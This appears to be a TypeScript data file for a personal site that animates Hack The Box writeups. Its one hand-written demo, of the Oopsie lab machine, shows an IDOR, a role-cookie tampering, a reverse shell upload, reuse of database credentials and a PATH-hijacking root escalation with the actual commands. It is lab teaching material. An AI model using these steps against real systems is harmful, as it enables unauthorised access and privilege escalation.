// Demos vivas de los writeups: la cadena de ataque contada en 4 pasos.
// Conceptuales: sin IPs ($TARGET), sin flags y con las credenciales tapadas (███).
// Incluyen los fallos reales de la sección "Mistakes and difficulties" de cada writeup.
// Si la máquina más reciente no tiene demo aquí, se genera una automática con sus técnicas.
export type Line = ["p" | "m" | "o" | "f", string]; // p=comando · m=salida · o=acierto · f=fallo
export interface Step { n: string; name: string; hint: string; lines: Line[] }

export const demos: Record<string, Step[]> = {
  oopsie: [
    { n: "01", name: "Recon", hint: "Dos puertos y un login escondido", lines: [
      ["p", "htb-scaffolder --name Oopsie --ip $TARGET"], ["m", "22/tcp  ssh   OpenSSH 7.6p1"], ["m", "80/tcp  http  Apache 2.4.29"],
      ["p", "ffuf -u http://$TARGET/FUZZ -w directory-list.txt"], ["f", "✗ el panel de login no aparece en el fuzzing"], ["o", "✓ estaba en el código fuente: /cdn-cgi/login/"]] },
    { n: "02", name: "Acceso", hint: "IDOR y una cookie que controla el cliente", lines: [
      ["m", "login como guest → admin.php?content=accounts&id=2"], ["p", "id=2 → id=1"], ["o", "✓ IDOR: se ve la cuenta de admin sin permiso"],
      ["m", "cookies: user=███  role=guest → role=admin"], ["o", "✓ formulario de subida desbloqueado"], ["f", "✗ subir la shell no basta: hay que pedirla por HTTP"], ["o", "✓ reverse shell como www-data"]] },
    { n: "03", name: "Escalada", hint: "Credenciales en el código y un grupo raro", lines: [
      ["p", "cat /var/www/html/cdn-cgi/login/db.php"], ["m", "mysqli_connect('localhost','robert','███',…)"], ["o", "✓ la contraseña se reutiliza por SSH → robert"],
      ["p", "id"], ["m", "groups=…,bugtracker"], ["p", "find / -group bugtracker 2>/dev/null"], ["m", "-rwsr-xr-- root bugtracker /usr/bin/bugtracker"]] },
    { n: "04", name: "Root", hint: "Un SUID que llama a cat sin ruta absoluta", lines: [
      ["m", "cat: /root/reports/99: No such file or directory"], ["o", "✓ llama a `cat` por nombre → PATH hijacking"],
      ["p", "echo '/bin/sh' > /tmp/cat && chmod +x /tmp/cat"], ["p", "export PATH=/tmp:$PATH && bugtracker"], ["o", "uid=0(root)"],
      ["f", "✗ después, cada `cat` abría otra shell de root: estaba al otro lado de mi propio ataque"]] },
  ],
};

const NAMES = ["Recon", "Acceso", "Escalada", "Root"];
/** Demo automática a partir de las técnicas (para máquinas sin demo escrita a mano). */
export function autoDemo(techniques: string[]): Step[] {
  const t = techniques.length ? techniques : ["Enumeración"];
  return NAMES.map((name, i): Step => {
    const mine = t.filter((_, k) => Math.min(3, Math.floor((k * 4) / t.length)) === i);
    return { n: `0${i + 1}`, name, hint: mine.join(" · ") || "—", lines: mine.length ? mine.map((x): Line => ["o", `✓ ${x}`]) : [["m", "…"]] };
  }).filter((s) => s.hint !== "—");
}
